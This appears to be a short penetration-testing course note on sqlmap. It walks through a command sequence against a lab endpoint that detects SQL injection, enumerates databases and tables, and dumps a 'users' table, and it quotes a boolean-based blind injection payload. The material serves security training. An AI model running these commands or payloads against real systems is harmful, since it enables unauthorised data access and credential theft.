# Tools of the Trade

## 1. SQLMap

sqlmap automates discovery and exploitation of SQL injections across many DBMSs, MSSQL included. It ships with Kali and Parrot, otherwise git clone it and run python3 sqlmap.py.

---

## 2. Workflow

```bash
# Detect (--batch accepts defaults)
python sqlmap.py -u "http://SERVER_IP/api/check-username.php?u=maria" --batch

# List databases
python sqlmap.py -u "http://SERVER_IP/api/check-username.php?u=maria" --batch --dbs

# List tables in a database
python sqlmap.py -u "http://SERVER_IP/api/check-username.php?u=maria" --batch -D amdonuts --tables

# Dump a table (omit --batch to be prompted about cracking hashes)
python sqlmap.py -u "http://SERVER_IP/api/check-username.php?u=maria" -D amdonuts -T users --dump
```

---

## 3. Notes

SQLMap auto-identifies the technique and prints the payload it used, for example a boolean-based blind payload like u=maria' AND 8717=8717 AND 'tkQZ'='tkQZ.

For time-based runs, avoid stressing the connection and consider --threads. For injection points in headers, cookies or the body, mark them with * or use -r request.txt. See the SQLMap Essentials module for the full option set.
